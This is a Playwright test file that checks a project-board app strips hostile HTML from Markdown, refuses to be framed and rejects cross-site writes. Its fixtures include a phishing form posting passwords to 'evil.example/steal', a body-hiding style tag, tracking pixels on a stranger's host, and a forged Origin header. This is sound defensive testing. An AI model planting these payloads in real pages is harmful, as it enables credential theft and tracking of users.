import { expect, test, type Locator, type Page } from "@playwright/test";
import { createProject, register, unique } from "./helpers";

/*
 * Text an agent copied in from anywhere stays text: no stylesheet, no style
 * attribute and no form reaches the page, wherever Markdown is drawn. No image
 * of another site loads, and no written attribute fakes a task key or a chip. And
 * nobody can frame the app, or write to it from another site with the
 * cookie of somebody signed in.
 */

const HOSTILE = [
  "Plain words stay.",
  "",
  "<style>body { display: none !important; }</style>",
  '<form action="https://evil.example/steal"><input name="password"><button>Sign in</button><select><option>a</option></select><textarea>x</textarea></form>',
  "",
  '<p style="position:fixed;inset:0;background:red">covered</p>',
  "",
  "- [x] shipped box",
  "- [ ] open box",
].join("\n");

const FORBIDDEN = "style, form, input, button, textarea, select, option, [style]";

/** A stranger's host. Nothing the board draws may make a browser ask it. */
const STRANGER = "tracker.example";

/** Text that would load a stranger's images, or fake a task link or a chip. */
function outside(memberId: string, taskKey: string): string {
  return [
    `![a cat](https://${STRANGER}/cat.png)`,
    "",
    `<img src="https://${STRANGER}/pixel.gif" width="1">`,
    "",
    `<img src="/favicon.ico" srcset="https://${STRANGER}/2x.png 2x" alt="srcset image">`,
    "",
    `<table><tr><td background="https://${STRANGER}/bg.png">cell</td></tr></table>`,
    "",
    `<a href="https://${STRANGER}/page" data-task-key="${taskKey}">fake key</a>`,
    "",
    `<span data-mention="${memberId}" data-tone="member" data-written="x">fake chip</span>`,
  ].join("\n");
}

/** The outside parts drew as links and words, and nothing loads from the stranger. */
async function drawnWithoutStrangers(box: Locator) {
  await expect(box).toHaveAttribute("data-rendered", "true");
  await expect(
    box.locator("img, [srcset], [background], [data-task-key], [data-mention]"),
  ).toHaveCount(0);
  await expect(box.getByRole("link", { name: "a cat" })).toHaveAttribute(
    "href",
    `https://${STRANGER}/cat.png`,
  );
  await expect(box.getByRole("link", { name: `https://${STRANGER}/pixel.gif` })).toHaveCount(1);
  await expect(box.getByRole("link", { name: "fake key" })).toHaveAttribute(
    "href",
    `https://${STRANGER}/page`,
  );
  await expect(box).toContainText("fake chip");
  await expect(box).toContainText("cell");
}

/** Every request a page makes to the stranger's host. */
function strangerCalls(page: Page): string[] {
  const calls: string[] = [];
  page.on("request", (r) => {
    if (new URL(r.url()).hostname === STRANGER) calls.push(r.url());
  });
  return calls;
}

/** The Markdown drew the words and none of the hostile parts. */
async function drawnAsText(page: Page, box: Locator) {
  // The plain text comes first and holds no tag; what counts is the HTML.
  await expect(box).toHaveAttribute("data-rendered", "true");
  await expect(box).toContainText("Plain words stay.");
  await expect(box).toContainText("covered");
  await expect(box.locator(FORBIDDEN)).toHaveCount(0);
  // GFM task boxes still draw, as spans.
  await expect(box.locator('[data-task-box][aria-checked="true"]')).toHaveCount(1);
  await expect(box.locator('[data-task-box][aria-checked="false"]')).toHaveCount(1);
  expect(await page.evaluate(() => getComputedStyle(document.body).display)).not.toBe("none");
}

/** The description is its live editor, which draws the source as words,
    and a GFM task box as its own checkbox and nothing else of a form. */
async function editedAsText(page: Page, box: Locator) {
  await expect(box).toContainText("Plain words stay.");
  await expect(box).toContainText("covered");
  const lines = box.locator(".cm-line");
  await expect(
    lines.locator("style, form, input:not(.cm-lp-task), button, textarea, select, option, [style]"),
  ).toHaveCount(0);
  await expect(lines.locator(".cm-lp-task")).toHaveCount(2);
  expect(await page.evaluate(() => getComputedStyle(document.body).display)).not.toBe("none");
}

function freshKey(): string {
  return `H${Math.random().toString(36).slice(2, 7).toUpperCase()}`;
}

test.describe("Hostile text", () => {
  test("draws no style or form in a description, a comment and a release note", async ({
    page,
    browser,
  }, testInfo) => {
    await register(page, "Careful Person");
    const projectId = await createProject(page, unique("Hostile"));
    const key = freshKey();
    const as = page.request;
    expect((await as.patch(`/api/projects/${projectId}`, { data: { key } })).ok()).toBe(true);

    const made = await as.post(`/api/projects/${projectId}/tasks`, {
      data: { title: "Pasted from a stranger", description: HOSTILE },
    });
    expect(made.ok()).toBe(true);
    const task = ((await made.json()) as { task: { id: string; key: string } }).task;
    const other = await as.post(`/api/projects/${projectId}/tasks`, {
      data: { title: "The task the fake key names" },
    });
    const target = ((await other.json()) as { task: { id: string; key: string } }).task;
    const members = (await (await as.get(`/api/projects/${projectId}/board`)).json()).members as {
      id: string;
    }[];
    const written = `${HOSTILE}\n\n${outside(members[0].id, target.key)}`;
    expect(
      (await as.post(`/api/tasks/${task.id}/comments`, { data: { body: written } })).ok(),
    ).toBe(true);

    const calls = strangerCalls(page);
    await page.goto(`/p/${projectId}?task=${task.key}`);
    await editedAsText(page, page.getByTestId("live-editor"));
    const comment = page.getByTestId("comment-markdown");
    await drawnAsText(page, comment);
    await drawnWithoutStrangers(comment);
    await page.screenshot({ path: testInfo.outputPath("seen-hostile-panel.png") });
    expect(calls).toEqual([]);

    // The fake key is a plain link: a click goes to its address, not the panel.
    await page.route(`https://${STRANGER}/**`, (route) =>
      route.fulfill({ contentType: "text/html", body: "<p>A stranger's page</p>" }),
    );
    await comment.getByRole("link", { name: "fake key" }).click();
    await expect(page).toHaveURL(`https://${STRANGER}/page`);
    await page.unroute(`https://${STRANGER}/**`);
    calls.length = 0;

    // A shipped release with the same note, in the app and on the public page.
    const property = await as.post(`/api/projects/${projectId}/properties`, {
      data: { name: "Version", type: "select", options: ["v1"] },
    });
    expect(property.ok()).toBe(true);
    const board = await (await as.get(`/api/projects/${projectId}/board`)).json();
    const version = (
      board.properties as { id: string; name: string; options: { id: string }[] }[]
    ).find((p) => p.name === "Version")!;
    expect((await as.patch(`/api/properties/${version.id}`, { data: { dated: true } })).ok()).toBe(
      true,
    );
    expect((await as.post(`/api/projects/${projectId}/releases`)).ok()).toBe(true);
    expect(
      (
        await as.patch(`/api/options/${version.options[0].id}`, {
          data: { shippedAt: "2026-09-01", note: written },
        })
      ).ok(),
    ).toBe(true);
    expect(
      (await as.patch(`/api/projects/${projectId}`, { data: { publicChangelog: true } })).ok(),
    ).toBe(true);

    await page.goto(`/p/${projectId}/changelog`);
    await drawnAsText(page, page.getByTestId("changelog-note"));
    await drawnWithoutStrangers(page.getByTestId("changelog-note"));
    expect(calls).toEqual([]);

    const stranger = await (await browser.newContext()).newPage();
    const strangers = strangerCalls(stranger);
    expect((await stranger.goto(`/changelog/${key.toLowerCase()}`))?.ok()).toBe(true);
    await drawnAsText(stranger, stranger.getByTestId("changelog-note"));
    await drawnWithoutStrangers(stranger.getByTestId("changelog-note"));
    await stranger.screenshot({ path: testInfo.outputPath("seen-hostile-changelog.png") });
    expect(strangers).toEqual([]);
  });

  test("every page and route refuses a frame", async ({ request }) => {
    for (const path of ["/login", "/", "/api/health", "/changelog/nothing-here"]) {
      const res = await request.get(path, { maxRedirects: 0 });
      /* The policy holds more directives (USH-534); this test is about the frame. */
      const csp = (res.headers()["content-security-policy"] ?? "").split(";").map((d) => d.trim());
      expect(csp, path).toContain("frame-ancestors 'none'");
      expect(res.headers()["x-frame-options"], path).toBe("DENY");
    }
  });

  test("a cookie write from another site answers 403; a token write with no Origin passes", async ({
    page,
    request,
  }) => {
    await register(page, "Signed In");
    const projectId = await createProject(page, unique("Origin"));
    const as = page.request;

    const forged = await as.post(`/api/projects/${projectId}/tasks`, {
      data: { title: "Forged" },
      headers: { Origin: "https://evil.example" },
    });
    expect(forged.status()).toBe(403);
    const sibling = await as.post(`/api/projects/${projectId}/tasks`, {
      data: { title: "Forged" },
      headers: { Origin: "https://blog.not-this-host.example" },
    });
    expect(sibling.status()).toBe(403);

    const here = new URL(page.url()).origin;
    const own = await as.post(`/api/projects/${projectId}/tasks`, {
      data: { title: "Mine" },
      headers: { Origin: here },
    });
    expect(own.ok()).toBe(true);

    const agent = await as.post(`/api/projects/${projectId}/agents`, { data: { name: "Reis" } });
    const agentId = ((await agent.json()) as { agent: { id: string } }).agent.id;
    const issued = await as.post(`/api/projects/${projectId}/agents/${agentId}/tokens`, {
      data: { name: "script" },
    });
    const secret = ((await issued.json()) as { secret: string }).secret;
    // `request` carries no cookie and sends no Origin, as a script does.
    const scripted = await request.post(`/api/projects/${projectId}/tasks`, {
      data: { title: "From a script" },
      headers: { Authorization: `Bearer ${secret}` },
    });
    expect(scripted.ok()).toBe(true);
  });
});
